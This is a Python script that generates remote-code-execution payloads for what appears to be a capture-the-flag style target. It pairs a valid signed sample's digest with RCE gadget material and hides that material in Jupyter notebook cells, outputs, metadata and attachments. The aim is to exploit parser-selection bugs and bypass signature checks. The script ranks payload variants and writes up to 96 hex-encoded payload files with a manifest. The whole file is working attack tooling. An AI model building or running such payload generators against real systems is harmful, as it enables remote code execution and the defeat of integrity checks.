#!/usr/bin/env python3
"""Build a compact queue for Jupyter .ipynb inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-ipynb-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def compact(obj: Any) -> bytes:
    return json.dumps(obj, ensure_ascii=True, separators=(",", ":")).encode("ascii")


def kv_lines(fields: list[tuple[str, str]]) -> list[str]:
    return [f"{key}={value}\n" for key, value in fields]


def text_blob(fields: list[tuple[str, str]]) -> str:
    return "".join(kv_lines(fields))


def base_cell(name: str, fields: list[tuple[str, str]], mode: str, active: bool = False) -> dict[str, Any]:
    meta = {"name": name, "cucumberRole": name}
    if active:
        meta["active"] = True
    if mode == "metadata":
        meta["cucumber"] = {key: value for key, value in fields}
        source: str | list[str] = [f"# {name}\n"]
    elif mode == "source_text":
        source = text_blob(fields)
    else:
        source = kv_lines(fields)
    return {
        "cell_type": "code",
        "execution_count": None,
        "metadata": meta,
        "outputs": [],
        "source": source,
    }


def output_cell(name: str, fields: list[tuple[str, str]], active: bool = False) -> dict[str, Any]:
    return {
        "cell_type": "code",
        "execution_count": 1,
        "metadata": {"name": name, "active": active},
        "source": [f"# output {name}\n"],
        "outputs": [
            {
                "output_type": "stream",
                "name": "stdout",
                "text": kv_lines(fields),
            }
        ],
    }


def attachment_cell(name: str, fields: list[tuple[str, str]], active: bool = False) -> dict[str, Any]:
    data = {key: {"text/plain": value} for key, value in fields}
    return {
        "cell_type": "markdown",
        "metadata": {"name": name, "active": active},
        "source": [f"![{name}](attachment:{name}.txt)\n"],
        "attachments": data,
    }


def notebook(cells: list[dict[str, Any]], active: str = "next", active_index: int = 1) -> bytes:
    return compact(
        {
            "cells": cells,
            "metadata": {
                "kernelspec": {"display_name": "Python 3", "language": "python", "name": "python3"},
                "language_info": {"name": "python"},
                "cucumber": {"active": active, "active_index": active_index},
            },
            "nbformat": 4,
            "nbformat_minor": 5,
        }
    )


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if "full_inner" in pattern or "outputs" in pattern or "attachments" in pattern:
        value += 25
    if value_mode in {"metadata", "outputs", "attachments"}:
        value += 12
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_mode:{rec.get('value_mode')}",
        f"cell_shape:{rec.get('cell_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    valid_b64_s = valid_b64.decode("ascii")
    valid_digest_s = valid_digest.decode("ascii")
    rce_b64_s = rce_b64.decode("ascii")
    valid_inner = valid_b64_s + valid_digest_s
    rce_inner = rce_b64_s + valid_digest_s
    rows: list[tuple[str, str, str, str, bytes]] = []
    modes = ["source_lines", "source_text", "metadata"]
    fieldsets = [
        ("save_digest", "save", "digest"),
        ("payload_sig", "payload", "sig"),
        ("data_hash", "data", "hash"),
    ]
    for fieldset, payload_key, digest_key in fieldsets:
        valid_fields = [(payload_key, valid_b64_s), (digest_key, valid_digest_s)]
        rce_fields = [(payload_key, rce_b64_s), (digest_key, valid_digest_s)]
        for mode in modes:
            rows.extend(
                [
                    ("ipynb_cells_valid_then_rce", fieldset, mode, "cells", notebook([base_cell("current", valid_fields, mode), base_cell("next", rce_fields, mode, True)])),
                    ("ipynb_cells_rce_then_valid", fieldset, mode, "cells", notebook([base_cell("next", rce_fields, mode, True), base_cell("current", valid_fields, mode)], "current", 0)),
                    (
                        "ipynb_index_one",
                        fieldset,
                        mode,
                        "indexed_cells",
                        notebook([base_cell("0", [("index", "0"), *valid_fields], mode), base_cell("1", [("index", "1"), *rce_fields], mode, True)], "1", 1),
                    ),
                ]
            )
        rows.extend(
            [
                ("ipynb_outputs_valid_then_rce", fieldset, "outputs", "outputs", notebook([output_cell("current", valid_fields), output_cell("next", rce_fields, True)])),
                ("ipynb_attachments_valid_then_rce", fieldset, "attachments", "attachments", notebook([attachment_cell("current", valid_fields), attachment_cell("next", rce_fields, True)])),
            ]
        )

    for mode in modes:
        valid_field = [("inner", valid_inner)]
        rce_field = [("inner", rce_inner)]
        rows.extend(
            [
                ("ipynb_full_inner_active_next", "inner", mode, "cells", notebook([base_cell("current", valid_field, mode), base_cell("next", rce_field, mode, True)])),
                ("ipynb_full_inner_index_one", "inner", mode, "indexed_cells", notebook([base_cell("0", [("index", "0"), *valid_field], mode), base_cell("1", [("index", "1"), *rce_field], mode, True)], "1", 1)),
            ]
        )
    rows.extend(
        [
            ("ipynb_full_inner_outputs", "inner", "outputs", "outputs", notebook([output_cell("current", [("inner", valid_inner)]), output_cell("next", [("inner", rce_inner)], True)])),
            ("ipynb_full_inner_attachments", "inner", "attachments", "attachments", notebook([attachment_cell("current", [("inner", valid_inner)]), attachment_cell("next", [("inner", rce_inner)], True)])),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_mode, cell_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_ipynb_{pattern_name}_{fieldset}_{value_mode}_{cell_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_ipynb",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_mode": value_mode,
                    "cell_shape": cell_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in Jupyter notebook cells/outputs/metadata to target ipynb parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_ipynb_rank"] = idx
        rec["inner_ipynb_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "value_modes": {}, "cell_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("cell_shapes", str(rec.get("cell_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
